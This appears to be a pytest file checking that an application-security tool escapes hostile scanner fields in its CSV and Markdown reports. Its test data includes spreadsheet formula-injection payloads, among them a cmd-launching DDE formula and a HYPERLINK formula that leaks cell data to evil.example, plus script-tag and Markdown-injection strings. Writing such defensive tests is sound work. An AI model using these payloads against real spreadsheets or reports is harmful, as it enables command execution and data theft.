"""Report fields must be rendered as data, not as commands or structure.

THREAT_MODEL.md asserts "Report fields are treated as data, not commands" — before this,
no such control existed. Finding titles are built from attacker-influenceable scanner
fields (`cve`, `package_name`, `source_rule_id`, `file_path`), so a hostile scanner report
could inject spreadsheet formulas into the CSV export and arbitrary Markdown structure
into the risk summary.
"""

from __future__ import annotations

import csv
from pathlib import Path

import pytest

from appsec_remediation_hub.application.service import AppService
from appsec_remediation_hub.domain.entities import FindingGroup
from appsec_remediation_hub.domain.enums import Category, NormalizedSeverity, PriorityClass
from appsec_remediation_hub.infrastructure.config import Settings

FORMULA_PAYLOADS = [
    "=cmd|' /C calc'!A0",
    '=HYPERLINK("http://evil.example/?x="&A1,"click")',
    "+1+1",
    "-1+1",
    "@SUM(A1:A9)",
    "\tleading tab",
]


def _group(group_id: str, title: str, owner: str = "platform") -> FindingGroup:
    return FindingGroup(
        id=group_id,
        title=title,
        category=Category.SCA,
        fingerprint=f"fp-{group_id}",
        severity=NormalizedSeverity.HIGH,
        owner=owner,
        score=70,
        priority_class=PriorityClass.HIGH,
    )


def _service_with_groups(tmp_path: Path, groups: list[FindingGroup]) -> AppService:
    service = AppService(Settings(database_url=f"sqlite:///{tmp_path / 'arh.db'}"))
    service.init_workspace()
    for group in groups:
        service.store.add_group(group)
    return service


@pytest.mark.parametrize("payload", FORMULA_PAYLOADS)
def test_csv_export_neutralizes_formula_payloads(tmp_path: Path, payload: str) -> None:
    service = _service_with_groups(tmp_path, [_group("FG-001", payload)])
    out = tmp_path / "risk.csv"

    service.generate_report("csv", out)

    with out.open(newline="", encoding="utf-8") as handle:
        rows = list(csv.DictReader(handle))
    title = rows[0]["title"]
    assert title.startswith("'"), f"formula payload was written unescaped: {title!r}"
    # The original text must still be readable to a human.
    assert payload.strip() in title


def test_csv_export_leaves_ordinary_titles_untouched(tmp_path: Path) -> None:
    service = _service_with_groups(tmp_path, [_group("FG-001", "CVE-2024-5535 in openssl")])
    out = tmp_path / "risk.csv"

    service.generate_report("csv", out)

    with out.open(newline="", encoding="utf-8") as handle:
        rows = list(csv.DictReader(handle))
    assert rows[0]["title"] == "CVE-2024-5535 in openssl"


def test_markdown_report_survives_a_newline_in_a_title(tmp_path: Path) -> None:
    hostile = "benign title\n\n## Injected Heading\n\n- Active exceptions: 999\n"
    service = _service_with_groups(
        tmp_path, [_group("FG-001", hostile), _group("FG-002", "real finding")]
    )

    report = service.render_risk_report()

    # The payload may survive as literal text inside the cell — what must not happen is it
    # becoming document structure. Markdown only interprets these at the start of a line.
    lines = report.splitlines()
    assert not any(line.lstrip().startswith("## Injected Heading") for line in lines)
    assert not any(line.lstrip().startswith("- Active exceptions: 999") for line in lines)
    # Both groups must still render as exactly one table row each.
    assert len([line for line in lines if line.startswith("| FG-")]) == 2


def test_markdown_report_escapes_pipes_so_columns_are_not_forged(tmp_path: Path) -> None:
    service = _service_with_groups(tmp_path, [_group("FG-001", "a | b | c")])

    report = service.render_risk_report()

    row = next(line for line in report.splitlines() if line.startswith("| FG-001"))
    # 5 declared columns => 6 unescaped pipes.
    assert row.count("|") - row.count("\\|") == 6


@pytest.mark.parametrize(
    "payload",
    [
        "title\x00with-nul",
        "title‮with-rtl-override",
        "title<script>alert(1)</script>",
        "title\rwith-cr",
    ],
)
def test_markdown_report_strips_unsafe_display_characters(tmp_path: Path, payload: str) -> None:
    service = _service_with_groups(tmp_path, [_group("FG-001", payload)])

    report = service.render_risk_report()

    assert "\x00" not in report
    assert "‮" not in report
    assert "<script>" not in report
    assert len([line for line in report.splitlines() if line.startswith("| FG-")]) == 1


def test_report_sanitizing_does_not_mutate_the_stored_group(tmp_path: Path) -> None:
    """The audit trail must still show exactly what the scanner reported."""
    hostile = "=cmd|' /C calc'!A0\nsecond line"
    service = _service_with_groups(tmp_path, [_group("FG-001", hostile)])

    service.generate_report("csv", tmp_path / "risk.csv")
    service.render_risk_report()

    stored = service.store.get_group("FG-001")
    assert stored is not None
    assert stored.title == hostile
